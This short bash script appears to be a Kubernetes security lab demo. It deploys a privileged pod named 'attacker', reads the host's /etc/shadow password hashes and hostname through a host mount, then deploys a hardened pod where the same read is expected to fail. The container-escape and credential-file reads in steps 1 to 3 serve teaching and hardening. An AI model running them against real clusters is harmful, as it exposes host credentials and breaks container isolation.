#!/usr/bin/env bash
echo "=== Privileged Pod Host Mount Attack ==="
echo ""
echo "--- Step 1: Deploy privileged pod ---"
kubectl apply -f privileged-pod.yaml
kubectl wait --for=condition=Ready pod/attacker --timeout=60s

echo ""
echo "--- Step 2: Read host /etc/shadow from inside pod ---"
kubectl exec attacker -- cat /host/etc/shadow 2>/dev/null | head -5

echo ""
echo "--- Step 3: Read host /etc/hostname ---"
kubectl exec attacker -- cat /host/etc/hostname

echo ""
echo "--- Cleanup ---"
kubectl delete pod attacker --grace-period=0 --force 2>/dev/null

echo ""
echo "--- Step 4: Deploy secure pod ---"
kubectl apply -f secure-pod.yaml
echo "Try: kubectl exec secure-pod -- cat /etc/shadow"
echo "(Should fail - read-only filesystem, non-root, no capabilities)"
